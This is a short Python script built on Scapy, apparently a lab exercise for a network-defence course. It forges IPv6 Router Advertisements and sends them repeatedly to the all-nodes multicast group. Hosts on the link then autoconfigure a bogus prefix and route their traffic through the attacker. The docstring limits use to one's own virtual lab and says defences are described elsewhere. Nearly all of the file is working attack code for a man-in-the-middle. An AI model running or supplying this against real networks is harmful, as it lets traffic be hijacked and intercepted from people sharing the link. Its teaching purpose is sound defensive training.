#!/usr/bin/env python3
"""
Rogue Router Advertisement / SLAAC injection.

By broadcasting a crafted Router Advertisement to the all-nodes multicast
group, an attacker can make link-local hosts autoconfigure an address from a
bogus prefix and install a default route through the attacker. Lab exercise
for Practical Network Defense; run only inside your own virtual lab. Defences
are in scripts/README.md.
"""
from scapy.all import IPv6, ICMPv6ND_RA, ICMPv6NDOptPrefixInfo, send

ATTACKER_LL  = "fe80::1"                 # our link-local, announced as the router
BOGUS_PREFIX = "2001:db8:bad:cafe::"     # prefix the victims will autoconfigure

pkt = (
    IPv6(src=ATTACKER_LL, dst="ff02::1")                      # all-nodes multicast
    / ICMPv6ND_RA(M=0, O=0)                                    # M=O=0 forces SLAAC
    / ICMPv6NDOptPrefixInfo(prefixlen=64, prefix=BOGUS_PREFIX, L=1, A=1)
)

send(pkt, loop=1, inter=3)
